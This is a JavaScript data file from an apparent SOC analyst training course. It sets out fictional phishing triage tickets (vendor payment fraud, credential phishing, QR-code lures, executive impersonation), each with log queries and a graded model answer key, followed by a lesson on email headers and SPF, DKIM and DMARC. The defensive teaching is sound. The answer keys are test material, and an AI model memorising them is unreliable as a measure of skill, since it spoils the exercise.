window.SOC_addTechniques([
  { id: 'T1566', name: 'T1566 Phishing' },
  { id: 'T1566.001', name: 'T1566.001 Phishing: Spearphishing Attachment' },
  { id: 'T1566.002', name: 'T1566.002 Phishing: Spearphishing Link' },
  { id: 'T1684', name: 'T1684 Social Engineering' },
  { id: 'T1684.001', name: 'T1684.001 Social Engineering: Impersonation' },
  { id: 'T1078', name: 'T1078 Valid Accounts' },
  { id: 'T1078.004', name: 'T1078.004 Valid Accounts: Cloud Accounts' },
  { id: 'T1204', name: 'T1204 User Execution' },
  { id: 'T1204.001', name: 'T1204.001 User Execution: Malicious Link' },
  { id: 'T1564', name: 'T1564 Hide Artifacts' },
  { id: 'T1564.008', name: 'T1564.008 Hide Artifacts: Email Hiding Rules' }
]);

window.SOC_addAlerts([
  { id: 'w6-queue', week: 6, title: 'Monday queue: reported emails and gateway alerts', note: 'Monday 2027-02-15, day shift. Ticket times are CST; header and log times are UTC (CST + 6 hours). Use the Investigate buttons on each ticket. Model answers are shown after each submission.' }
], [
{
  id: 'KST-6101', set: 'w6-queue', time: '2027-02-15 07:22 CST', source: 'Phishing report button', toolSeverity: 'Low',
  title: 'User-reported phishing: "Your commercial account statement is ready"',
  context: [['Reporter', 'dlang (Finance, accounts payable)'], ['From', '"First Prairie Bank" <statements@fprairiebank.example>'], ['Gateway verdict', 'Delivered, no detections']],
  evidence: `Reported 07:21 CST by dlang: "Bank emails come from a different address every time. Is this real?"
Received:     07:05 CST (13:05 UTC) to dlang@kestrelmfg.example
Return-Path:  bounces+4471902-kst=kestrelmfg.example@em.esp-mailer.example
Links:        1 (hxxps://em.esp-mailer[.]example/c/4471902?l=stmt)    Attachments: none`,
  pivots: [['Vendor register', 'First Prairie Bank is Kestrel\'s commercial bank. Its statements have always been sent through a bulk mail service.'], ['DNS (gateway cache)', '_dmarc.fprairiebank.example publishes p=reject. esp1._domainkey.fprairiebank.example publishes a DKIM public key.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Mail trace: everything from this sender today', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace from_header="statements@fprairiebank.example" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time recipient subject status sender_ip', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' },
    { label: 'Proxy: where did dlang\'s click go?', tool: 'search', q: 'index=proxy sourcetype=kestrel:proxy user=dlang (url="*esp-mailer*" OR url="*fprairiebank*") earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time user method url status', datasets: ['w06-proxy-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' }
  ],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1566', 'T1566.002'], escalate: false },
  explain: 'Legitimate. The bank signs with DKIM d=fprairiebank.example, which aligns with the From domain, so DMARC passes under a p=reject policy. SPF passed for em.esp-mailer.example, the mail service\'s bounce domain, which does not align, but DMARC needs only one aligned pass. dlang\'s click went through the mail service\'s tracker to the bank\'s own site. The phishing the report describes did not happen: the message is the bank\'s real statement, so this is a false positive, P4 (not a benign true positive: no phishing took place to be authorized). Thank dlang: questioning a sender that changes is exactly the right habit.'
},
{
  id: 'KST-6102', set: 'w6-queue', time: '2027-02-15 07:43 CST', source: 'Email security gateway', toolSeverity: 'Medium',
  title: 'Malicious attachment quarantined: Remittance_INV-55120.docm',
  context: [['Sender', 'ap@co1dwaterbearings.example'], ['Recipients', 'Finance users (see the mail trace)'], ['Asset criticality', 'Standard']],
  evidence: `07:41 CST  Subject: Remittance advice INV-55120
Attachment:  Remittance_INV-55120.docm
SHA-256:     350d77c6a2924e3848fe416ab146e26cd4b573641f3575c93119c95ca72a1c1b
Sandbox:     Malicious (Word macro starts a script host that fetches a remote file)
Action:      Quarantine
SPF pass   DKIM pass   DMARC pass (p=none) for co1dwaterbearings.example`,
  pivots: [['Quarantine log', 'No release requests so far.'], ['Analysis', 'The quarantined copy is queued on the analysis VM for Tuesday\'s attachment triage (item A1).']],
  links: [
    { label: 'Open the gateway header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Mail trace: who was sent the attachment?', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace attachment="Remittance_INV-55120.docm" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time recipient status sender_ip', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' },
    { label: 'Proxy: has anyone browsed to the sender domain?', tool: 'search', q: 'index=proxy sourcetype=kestrel:proxy url="*co1dwaterbearings*" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | stats count by user url', datasets: ['w06-proxy-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' }
  ],
  answer: { disposition: 'tp', severity: 'P4', techniques: ['T1566.001', 'T1566'], escalate: false },
  explain: 'A real malicious attachment (T1566.001) stopped at delivery: every copy is in quarantine, nobody asked for a release, and the proxy shows no visits to the sender. True positive, P4. The part that matters most is the sender: co1dwaterbearings.example uses the digit 1 in place of the letter l in Kestrel\'s bearing supplier\'s domain. Block the whole domain at the gateway now, not just the hash. An analyst who did that at 07:45 would have stopped KST-6103 before it arrived.'
},
{
  id: 'KST-6103', set: 'w6-queue', time: '2027-02-15 08:34 CST', source: 'Phishing report button', toolSeverity: 'Low',
  title: 'User-reported: "Updated remittance details for Kestrel account 40-2291"',
  context: [['Reporter', 'mreyes (Purchasing manager, approves supplier payments)'], ['From', '"Coldwater Bearings Accounts" <ap@co1dwaterbearings.example>'], ['Gateway verdict', 'Delivered; attachment Coldwater_Bank_Letter.pdf clean']],
  evidence: `Reported 08:33 CST by mreyes: "Coldwater never told us about a bank change. Before I forward this to AP, can you check it?"
Received 08:20 CST. Body: "our bank has changed. Please update the remittance account for all
open Coldwater invoices before Friday's payment run. New details attached."
Attachment: Coldwater_Bank_Letter.pdf (new account and routing numbers, no active content)`,
  pivots: [['WHOIS', 'co1dwaterbearings.example created 2027-02-12 19:44 UTC. coldwaterbearings.example created 2009-06-03.'], ['Accounts payable', 'No bank detail change has been entered for Coldwater. Friday\'s payment run includes three open Coldwater invoices.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Mail trace: everything from the lookalike domain', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace envelope_sender="*@co1dwaterbearings.example" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time recipient subject status attachment', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1684.001', 'T1684', 'T1566.001', 'T1566'], escalate: false },
  explain: 'Vendor payment fraud, a form of business email compromise. The sender domain is a three-day-old lookalike of Coldwater Bearings, and SPF, DKIM and DMARC all pass because the attacker owns it: authentication proves who sent it, not that they are trustworthy. Nothing was changed and no credentials were involved, so true positive, P3, no escalation, but the business action is urgent: tell accounts payable to hold any Coldwater bank change and verify by phone on a number from the vendor file, never one from the email. The mail trace shows the same domain sent the quarantined macro document (KST-6102) and a delivered follow-up to dlang ("RE: Updated remittance details"): purge both delivered messages, warn dlang, and block the domain.'
},
{
  id: 'KST-6104', set: 'w6-queue', time: '2027-02-15 09:22 CST', source: 'Phishing report button', toolSeverity: 'Low',
  title: 'User-reported: "Open enrollment changes: action required by Feb 19"',
  context: [['Reporter', 'smorales (HR generalist)'], ['From', '"Kestrel HR Benefits" <hr-benefits@kestrelmfg-hr.example>'], ['Gateway verdict', 'Delivered to 9 mailboxes']],
  evidence: `Reported 09:18 CST by smorales: "This isn't from us. HR does not use this address and enrollment closed in November."
Received 08:48 CST. Button "Review my benefits" -> hxxps://benefits.kestrelmfg-hr[.]example/enroll/login?e=<Base64 user name>
URL category at delivery: Newly Registered Domain (allowed)`,
  pivots: [['WHOIS', 'kestrelmfg-hr.example created 2027-02-13.'], ['Entra ID Protection', 'One medium user-risk detection at 09:04 CST today: unfamiliar sign-in properties.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Proxy: who loaded or submitted the page?', tool: 'search', q: 'index=proxy sourcetype=kestrel:proxy url="*kestrelmfg-hr.example*" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time user src_ip method url status bytes_out', datasets: ['w06-proxy-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' },
    { label: 'Mail trace: recipients', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace envelope_sender="*@kestrelmfg-hr.example" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | stats dc(recipient) AS recipients values(status) AS status', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' },
    { label: 'Open Kestrel Identity Admin', tool: 'identity', scenario: 'w06-queue' }
  ],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1566.002', 'T1566', 'T1078', 'T1078.004', 'T1564.008', 'T1564'], escalate: true },
  explain: 'Credential phishing from a lookalike of Kestrel\'s own domain (T1566.002), and it worked. Exactly one user POSTed the form, at 09:03:12 CST. 28 seconds later the attacker signed in as that user from 198.51.100.233 with the correct password, and the user approved the push because he thought it was his own sign-in. The attacker then used that session to open Exchange Online (T1078 Valid Accounts) and created a rule named "." that moves anything mentioning password, phishing, security or suspicious to a folder nobody opens and marks it read (T1564.008), so the user would not see the SOC\'s warning. Confirmed compromise of a standard account: P2, escalate. Contain in order: revoke sessions, reset the password, then remove the rule. Removing the rule first lets the attacker put it back; revoking without a reset sends the attacker straight back to the password prompt. pjordan and nsantos only loaded the page, with no POST: no reset, but tell them. Purge all nine copies and block the domain.'
},
{
  id: 'KST-6105', set: 'w6-queue', time: '2027-02-15 09:52 CST', source: 'Phishing report button', toolSeverity: 'Low',
  title: 'User-reported: "Purchase order 7781 awaiting your approval"',
  context: [['Reporter', 'mreyes (Purchasing manager)'], ['From', '"Kestrel Purchasing Approvals" <noreply@po-notify.example>'], ['Gateway verdict', 'Delivered; PDF clean (no active content)']],
  evidence: `Reported 09:50 CST by mreyes: "The PDF only has a QR code and says scan with your phone to approve PO 7781
before 5 PM. We approve POs in the ERP, not by phone."
Attachment: Purchase_Order_7781.pdf   SHA-256 eaf01ea41caee66c819e85cbd11c9f278484389f1def4efefae39651bec324e3
PDF scan:   no links, no JavaScript, no embedded files. One image.`,
  pivots: [['ERP', 'PO 7781 is a real Coldwater order, already approved on 2027-02-02. Order numbers appear in supplier emails, so outsiders can learn them.'], ['Attachment analysis', 'The PDF is queued as item A5 for Tuesday\'s attachment triage.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Mail trace: recipients', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace subject="Purchase order 7781*" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time recipient status attachment', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' },
    { label: 'Proxy: any visits to the sender or a punycode host?', tool: 'search', q: 'index=proxy sourcetype=kestrel:proxy (url="*po-notify*" OR url="*xn--*") earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time user url', datasets: ['w06-proxy-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' },
    { label: 'Identity Admin: Purchasing sign-ins', tool: 'identity', scenario: 'w06-queue', view: 'signins' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1566.001', 'T1566.002', 'T1566'], escalate: false },
  explain: 'QR code phishing. The URL is inside an image, so the gateway\'s link scanning had nothing to check, and the victim is told to use a phone, which is outside the proxy and EDR. That is why the empty proxy search proves nothing on its own. The sign-in logs are the safety net: the six Purchasing recipients signed in only from the office and known home addresses. No evidence of a submission: true positive, P3. Purge the six copies, block the sender, ask Purchasing to report if anyone scanned the code, and look at their sign-ins again tomorrow.'
},
{
  id: 'KST-6106', set: 'w6-queue', time: '2027-02-15 09:58 CST', source: 'Phishing report button', toolSeverity: 'Low',
  title: 'User-reported from Junk: wire request from "Tom Brennan"',
  context: [['Reporter', 'dlang (Finance, accounts payable)'], ['From', '"Tom Brennan" <tbrennan@kestrelmfg.example>'], ['Gateway verdict', 'Junk (DMARC policy)']],
  evidence: `Reported 09:57 CST by dlang from his Junk folder.
Subject: =?UTF-8?B?VXJnZW50OiB3aXJlICQ0OCw3NTAgdG9kYXk=?=
Body:    "Dale, I need you to handle a confidential wire before 3pm. I am in meetings
          all day so reply here only. Details to follow.  Tom"`,
  pivots: [['CIO\'s assistant', 'Tom Brennan is in the Kansas City office today and did not send any wire request.'], ['Finance policy', 'Wires over $10,000 need two approvers and a call-back to a number on file.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Open CyberChef', tool: 'decoder', scenario: 'w06-obfuscated' },
    { label: 'Mail trace: who got it, and did anyone reply?', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace (message_id="*WIN-8QK2M1*" OR recipient="*@quickmail-box.test") earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time direction envelope_sender recipient status', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1684.001', 'T1684', 'T1566'], escalate: false },
  explain: 'Executive impersonation (T1684.001) using Kestrel\'s own domain in From. SPF failed for the real sending IP, there was no DKIM signature, and DMARC failed, so Kestrel\'s p=quarantine policy sent it to Junk. Reply-To points to a free webmail address, the Message-ID was made on a workstation, and the encoded subject hides the word "wire" from keyword filters. Three Finance users received it, all in Junk, and nobody replied. True positive, P3, no escalation. Recommend moving Kestrel\'s DMARC policy to p=reject so this never reaches Junk.'
},
{
  id: 'KST-6107', set: 'w6-queue', time: '2027-02-15 10:15 CST', source: 'Phishing report button', toolSeverity: 'Low',
  title: 'User-reported: "Pump industry weekly"',
  context: [['Reporter', 'kpatel (Finance, accounts payable clerk)'], ['From', '"Pump World News" <news@pumpworld-news.example>'], ['Gateway verdict', 'Delivered']],
  evidence: `Reported 10:13 CST by kpatel: "No SPF, no DKIM, no DMARC. Isn't that what phishing looks like?"
Received 10:00 CST. List-Unsubscribe present. All links point to pumpworld-news.example.`,
  pivots: [['Subscription', 'kpatel subscribed on 2025-03-04 through the Pump World website; the confirmation email is on file.'], ['History', 'The same sender has delivered to Kestrel staff every Monday at 10:00 CST since 2024.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Mail trace: this sender today', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace from_header="news@pumpworld-news.example" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | stats count dc(recipient) AS recipients values(sender_ip) AS ip', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' },
    { label: 'Proxy: newsletter clicks', tool: 'search', q: 'index=proxy sourcetype=kestrel:proxy url="*pumpworld-news*" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time user url category action', datasets: ['w06-proxy-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' }
  ],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1566', 'T1566.002'], escalate: false },
  explain: 'A subscribed newsletter. SPF, DKIM and DMARC "none" means the publisher set nothing up, which is poor practice but not a failure and not evidence of malice; nothing here impersonates anyone. The links go to the publication\'s own site (category News). The phishing the report describes did not happen, so this is a false positive, P4. Explain the difference between "none" and "fail" to kpatel and show him how to unsubscribe if he no longer wants it.'
},
{
  id: 'KST-6108', set: 'w6-queue', time: '2027-02-15 10:42 CST', source: 'Phishing report button', toolSeverity: 'Low',
  title: 'User-reported: "Invoice 55120"',
  context: [['Reporter', 'ahughes (Finance, accountant)'], ['From', '"Coldwater Bearings Billing" <invoices@coldwaterbearings.example>'], ['Gateway verdict', 'Delivered; Invoice_55120.pdf clean']],
  evidence: `Reported 10:40 CST by ahughes: "After the remittance email this morning I don't trust anything from Coldwater. Is this one real?"
Received 10:20 CST. Attachment: Invoice_55120.pdf (sandbox: clean). No bank details in the body;
payment terms net 30 to the account on file.`,
  pivots: [['ERP', 'Invoice 55120 matches the PO 7781 goods receipt of 2027-02-12, same amount.'], ['Supplier portal', 'ahughes opened the invoice on the Coldwater supplier portal at 10:30 CST.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Mail trace: both "Coldwater" domains side by side', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace envelope_sender="*waterbearings.example" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | stats count dc(recipient) AS recipients values(status) AS status BY envelope_sender sender_ip', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' }
  ],
  answer: { disposition: 'fp', severity: 'P4', techniques: ['none', 'T1566', 'T1566.001'], escalate: false },
  explain: 'The real supplier. The domain is coldwaterbearings.example, SPF passes from 192.0.2.20, DKIM is signed by the same domain, DMARC passes under p=reject, the Received chain starts at Coldwater\'s own ERP server, and the invoice matches a real PO with no bank change. No phishing happened, so this is a false positive, P4. Put this header next to KST-6103: same display name, different domain, different IP, and a three-day-old domain. Tell ahughes it was the right call to ask.'
},
{
  id: 'KST-6109', set: 'w6-queue', time: '2027-02-15 11:10 CST', source: 'Phishing report button', toolSeverity: 'Low',
  title: 'User-reported: "Are you at your desk?" from "Tom Brennan"',
  context: [['Reporter', 'gwright (Finance)'], ['From', '"Tom Brennan" <tom.brennan.kmfg@freemail.example>'], ['Gateway verdict', 'Delivered to 7 mailboxes']],
  evidence: `Reported 11:08 CST by gwright: "Tom never emails me from a personal address."
Received 10:52 CST. Body: "Are you at your desk? I need a quick favor and I am stuck in a meeting.
Sent from my phone"`,
  pivots: [['CIO\'s assistant', 'Tom Brennan does not use personal email for work and is in a budget meeting until noon.'], ['Pattern', 'Gift card scams open with a harmless question and ask for gift card codes in the second email.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Mail trace: recipients and replies', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace (from_header="tom.brennan.kmfg@freemail.example" OR recipient="tom.brennan.kmfg@freemail.example") earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time direction envelope_sender recipient subject status', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1684.001', 'T1684', 'T1566'], escalate: false },
  explain: 'Display-name impersonation of the CIO from a free webmail account (T1684.001). Authentication passes because it really is freemail.example. The mail trace shows one outbound reply at 10:58 CST, so the scam is in progress: phone that user now, out of band, and tell them not to buy anything. No account compromise and no money lost yet: true positive, P3. Block the sender, purge the seven copies, and escalate as fraud if any gift card codes were sent.'
},
{
  id: 'KST-6110', set: 'w6-queue', time: '2027-02-15 11:44 CST', source: 'Web proxy', toolSeverity: 'Medium',
  title: 'Click from a Junk-foldered message to a newly registered domain',
  context: [['User', 'tlopez (Plant 1 operations)'], ['Source IP', '10.30.4.56'], ['Asset criticality', 'Standard']],
  evidence: `11:41:20 CST  tlopez  GET hxxps://mailbox-upgrade[.]test/owa/quota?u=dGxvcGV6  200  18,077 bytes in
Category: Newly Registered Domain (allowed)
Correlated message: "Mailbox storage full" from it-helpdesk@kestrelmfg.example, delivered to Junk 11:30 CST`,
  pivots: [['IT service desk', 'The help desk never sends quota warnings by email. tlopez uses 3 GB of a 100 GB mailbox.'], ['EDR', 'No downloads and no new processes on tlopez\'s laptop after the click.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Proxy: every request to the domain', tool: 'search', q: 'index=proxy sourcetype=kestrel:proxy url="*mailbox-upgrade*" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | table _time user method url status bytes_out', datasets: ['w06-proxy-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' },
    { label: 'Mail trace: recipients and where it landed', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace subject="Mailbox storage full" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | stats dc(recipient) AS recipients BY status sender_ip', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' }
  ],
  answer: { disposition: 'tp', severity: 'P3', techniques: ['T1566.002', 'T1566', 'T1204.001', 'T1204'], escalate: false },
  explain: 'A spoof of Kestrel\'s own help desk from an outside IP: SPF and DMARC fail, so it went to Junk, and tlopez opened it from there anyway. The proxy shows two GETs and no POST, so no credentials were sent, and EDR saw nothing new. Clicked, not submitted: true positive, P3, no escalation. Block the domain, delete the twelve Junk copies, and remind tlopez that Junk is junk for a reason. If he later says he typed his password, reopen this and check his sign-ins.'
},
{
  id: 'KST-6111', set: 'w6-queue', time: '2027-02-15 11:52 CST', source: 'Web proxy', toolSeverity: 'Medium',
  title: '4 users clicked links to a newly registered domain',
  context: [['Domain', 'parking-permit-portal.example (registered 2027-02-01)'], ['Users', 'hkim, vchen, dmiller, eolsen'], ['Asset criticality', 'Standard']],
  evidence: `11:05 to 11:48 CST  4 users  GET hxxps://parking-permit-portal[.]example/renew?id=...
Category: Newly Registered Domain (allowed)
Source message: "Your parking permit expires Friday", delivered 10:00 CST`,
  pivots: [['Change calendar', 'CHG-2281: "Q1 phishing awareness simulation (parking permit lure) by the awareness vendor, 10:00 to 16:00 CST today. Sending IP 203.0.113.49, tagged with header X-KST-PhishSim." Owner: Dana Whitfield.'], ['Awareness vendor', 'The landing page shows a training message. It does not collect passwords.']],
  links: [
    { label: 'Open the header in the Header Analyzer', tool: 'mailhdr', scenario: 'w06-queue' },
    { label: 'Mail trace: the campaign', tool: 'search', q: 'index=email sourcetype=kestrel:mailtrace subject="Your parking permit expires Friday" earliest="02/15/2027:00:00:00" latest="02/16/2027:00:00:00" | stats dc(recipient) AS recipients BY sender_ip status', datasets: ['w06-mail-trace-2027-02-15'], earliest: '02/15/2027:00:00:00', latest: '02/16/2027:00:00:00' }
  ],
  answer: { disposition: 'btp', severity: 'P4', techniques: ['none', 'T1566.002', 'T1566'], escalate: false },
  explain: 'Kestrel\'s own phishing simulation. The header carries X-KST-PhishSim: CHG-2281, the sending IP matches the change, and the window is right. The clicks really happened, so the rule fired correctly on authorized activity: benign true positive, P4, cite CHG-2281. Do not block the domain or warn all staff, which would spoil the exercise; the click results go to the awareness team.'
}
]);

window.SOC_WEEKS.push({
  n: 6,
  status: 'ready',
  title: 'Email, phishing and malware triage',
  goal: 'Take a reported email from inbox to contained: verdict, scope, payload behavior and cleanup.',
  objectives: ['1.2', '1.3'],
  tools: ['SOC Console', 'Kestrel Header Analyzer', 'Kestrel Search', 'CyberChef', 'Kestrel Terminal (oletools, pdfid, 7z, lnkparse, onedump, diec, upx, FLOSS, capa)', 'Kestrel YARA Lab', 'Kestrel Identity Admin', 'Kestrel Case Manager'],
  deliverable: 'Phishing analysis report + YARA rule',
  days: [
    {
      n: 1,
      title: 'Reading an email like an analyst',
      summary: 'Headers, SPF, DKIM and DMARC; verdicts on 15 emails.',
      learn: { html: `
<p>Phishing is still the most common way attackers get into a company like Kestrel. The SOC sees it from three directions: the email security gateway blocks or flags a message, a user presses the <strong>Report</strong> button in Outlook, or an EDR alert fires after someone has already opened an attachment. In every case the first job is the same: take the email apart and decide what it really is. This week you learn to do that from the raw message, without trusting anything the email client shows you.</p>

<h4>How a message travels</h4>
<p>Email moves between programs that each have a name you will see in headers and on the exam:</p>
<table>
<tr><th>Component</th><th>What it does</th><th>Kestrel example</th></tr>
<tr><td>MUA (mail user agent)</td><td>The client a person writes and reads mail in.</td><td>Outlook on a laptop</td></tr>
<tr><td>MSA (mail submission agent)</td><td>Accepts mail from an authenticated user, usually on port 587.</td><td>Microsoft 365</td></tr>
<tr><td>MTA (mail transfer agent)</td><td>Relays mail between servers over SMTP on port 25.</td><td>The sender's mail server, Kestrel's gateway</td></tr>
<tr><td>MX record</td><td>DNS record that says which host receives mail for a domain.</td><td><code>kestrelmfg.example MX 10 mx1.kestrelmfg.example</code></td></tr>
<tr><td>MDA (mail delivery agent)</td><td>Puts the message into the mailbox.</td><td>Exchange</td></tr>
</table>
<p>Kestrel's inbound path is: the internet sends to <code>mx1.kestrelmfg.example</code> (the email security gateway, public IP 203.0.113.15), which scans the message, stamps its authentication results, and relays it to <code>KST-EXCH-HYB-01</code> (10.20.2.40), which hands it to the mailbox. Every server that handles a message adds a <code>Received</code> header <em>at the top</em>. That one rule drives how you read headers.</p>

<h4>The envelope and the letter</h4>
<p>An email has two sets of addresses, just like a paper letter has an envelope and a letterhead. The SMTP conversation between servers carries the <strong>envelope</strong>. The message itself carries the <strong>headers</strong> the user sees. Here is a real-looking SMTP session:</p>
<pre class="data">S: 220 mx1.kestrelmfg.example ESMTP
C: EHLO mail.ship-notice.example
S: 250-mx1.kestrelmfg.example
C: MAIL FROM:&lt;bounce-7731@mailer.ship-notice.example&gt;
S: 250 2.1.0 Ok
C: RCPT TO:&lt;mreyes@kestrelmfg.example&gt;
S: 250 2.1.5 Ok
C: DATA
S: 354 End data with &lt;CR&gt;&lt;LF&gt;.&lt;CR&gt;&lt;LF&gt;
C: From: "Ship Notice" &lt;alerts@ship-notice.example&gt;
C: To: "Maria Reyes" &lt;mreyes@kestrelmfg.example&gt;
C: Subject: Your shipment is on the way
C: (blank line, then the body)
C: .
S: 250 2.0.0 Ok: queued as 4Wq8Zr1Kx2z</pre>
<table>
<tr><th>Name</th><th>Also called</th><th>Where it comes from</th><th>Who sees it</th></tr>
<tr><td>Envelope sender</td><td>MAIL FROM, RFC5321.MailFrom, return path, bounce address</td><td>The <code>MAIL FROM</code> command</td><td>Servers. The receiving server copies it into the <code>Return-Path</code> header.</td></tr>
<tr><td>Header From</td><td>RFC5322.From, "friendly from"</td><td>The <code>From:</code> line inside DATA</td><td>The user. Outlook shows this and often only the display name.</td></tr>
<tr><td>HELO/EHLO name</td><td>HELO identity</td><td>The <code>EHLO</code> command</td><td>Servers. It appears in the first part of a Received header.</td></tr>
</table>
<p>Nothing in SMTP forces the envelope sender and the header From to match, and nothing forces the display name to match the address. Bulk mail services legitimately use their own bounce domain in MAIL FROM. Attackers use the same freedom to show a trusted name in From. SPF, DKIM and DMARC exist to close that gap.</p>

<h4>The header fields that matter</h4>
<table>
<tr><th>Header</th><th>What it tells you</th><th>Can the sender forge it?</th></tr>
<tr><td><code>Received</code></td><td>One per hop: which host handed the message to which host, when, and the connecting IP.</td><td>Yes, for every hop before your own server. Only hops your servers added are trustworthy.</td></tr>
<tr><td><code>Return-Path</code></td><td>The envelope sender, written by the final receiving server.</td><td>The value is whatever the sender put in MAIL FROM.</td></tr>
<tr><td><code>From</code></td><td>The sender the user sees.</td><td>Yes. DMARC is what checks it.</td></tr>
<tr><td><code>Reply-To</code></td><td>Where replies go. A Reply-To that differs from From is a classic BEC tell.</td><td>Yes.</td></tr>
<tr><td><code>Message-ID</code></td><td>Unique ID set by the sending client or server, usually <code>&lt;unique@host-or-domain&gt;</code>. Useful for searching the mail trace.</td><td>Yes. A Message-ID domain that matches neither the From domain nor any known sending service is a weak indicator.</td></tr>
<tr><td><code>Date</code></td><td>When the sender's client says it wrote the message, with its UTC offset.</td><td>Yes.</td></tr>
<tr><td><code>Authentication-Results</code></td><td>The SPF, DKIM and DMARC results your gateway computed.</td><td>Only trust the one stamped by your own gateway (it names itself first).</td></tr>
<tr><td><code>DKIM-Signature</code></td><td>The sender domain's cryptographic signature.</td><td>It can be copied, but it will not verify if the message was changed.</td></tr>
<tr><td><code>ARC-*</code></td><td>Authenticated Received Chain: forwarders record the results they saw so later hops can trust them.</td><td>Each ARC set is signed by the forwarder that added it.</td></tr>
<tr><td><code>X-</code> headers</td><td>Vendor or client extras: <code>X-Mailer</code>, <code>X-Originating-IP</code>, gateway verdicts.</td><td>Yes, unless your own gateway added them.</td></tr>
</table>
<p>Subjects and display names that contain non-ASCII text are carried as <strong>encoded words</strong>: <code>=?charset?B?...?=</code> means the middle part is Base64, and <code>=?charset?Q?...?=</code> means quoted-printable. Attackers also encode plain English this way to slip past keyword filters. Paste the Base64 part into CyberChef and use <strong>From Base64</strong> to read it.</p>

<h4>Reading the Received chain bottom-up</h4>
<p>Because each server adds its Received line on top, the <strong>bottom</strong> Received header is the oldest and the top one is the newest. Read from the bottom up to follow the message from sender to inbox. Each line has the same shape:</p>
<pre class="data">Received: from HELO-name (reverse-DNS-name [connecting-IP])
        by receiving-host (software) with protocol id queue-id
        for &lt;recipient&gt;; timestamp</pre>
<p>The part in parentheses was written by the <em>receiving</em> server about what it saw. The HELO name is just what the sender claimed. Here is a short chain:</p>
<pre class="data">Received: from mx1.kestrelmfg.example (mx1.kestrelmfg.example [203.0.113.15])
        by KST-EXCH-HYB-01.corp.kestrelmfg.example (10.20.2.40) with ESMTPS id 1C88A0F2
        for &lt;anovak@kestrelmfg.example&gt;; Mon, 15 Feb 2027 16:10:04 +0000
